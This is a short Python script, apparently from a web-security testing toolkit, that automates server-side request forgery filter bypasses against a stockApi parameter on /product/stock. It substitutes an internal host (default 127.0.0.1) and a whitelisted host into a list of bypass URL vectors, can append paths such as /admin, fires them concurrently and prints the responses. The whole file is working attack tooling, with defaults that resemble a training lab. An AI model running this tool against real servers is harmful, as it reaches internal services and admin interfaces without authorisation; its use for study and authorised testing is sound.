#!/usr/bin/env python3
import argparse
from concurrent.futures import ThreadPoolExecutor

from ..client import base_parser
from . import vectors

WORKERS = 15


def main() -> None:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("--path", default="/product/stock")
    ap.add_argument("--param", default="stockApi")
    ap.add_argument("--body", default=vectors.BODY)
    ap.add_argument("--scheme", default="http", choices=["http", "https", "keep"])
    ap.add_argument("--internal", default="127.0.0.1", help="host to smuggle in (replaces internal.com)")
    ap.add_argument("--allowed", default="allowed.com", help="whitelisted host (replaces allowed.com)")
    ap.add_argument("--suffix", default="", help="appended to each candidate, e.g. /admin")
    ap.add_argument("--list", default="absoluteurl")
    args = ap.parse_args()

    cands = []
    for line in vectors.load(args.list):
        v = line.replace("internal.com", args.internal).replace("allowed.com", args.allowed)
        cands.append(vectors.rescheme(v, args.scheme) + args.suffix)

    def fire(v: str):
        try:
            r = vectors.send(args.url, args.path, args.param, v, body=args.body, session=args.session)
            return v, r.status_code, len(r.text), r.text[:50].replace("\n", " ")
        except Exception as e:  # noqa: BLE001
            return v, "ERR", 0, str(e)[:50]

    with ThreadPoolExecutor(max_workers=WORKERS) as ex:
        rows = list(ex.map(fire, cands))
    for v, st, ln, snip in rows:
        print(f"{st:>4} {ln:>7}  {v[:58]:<58}  {snip}")


if __name__ == "__main__":
    main()
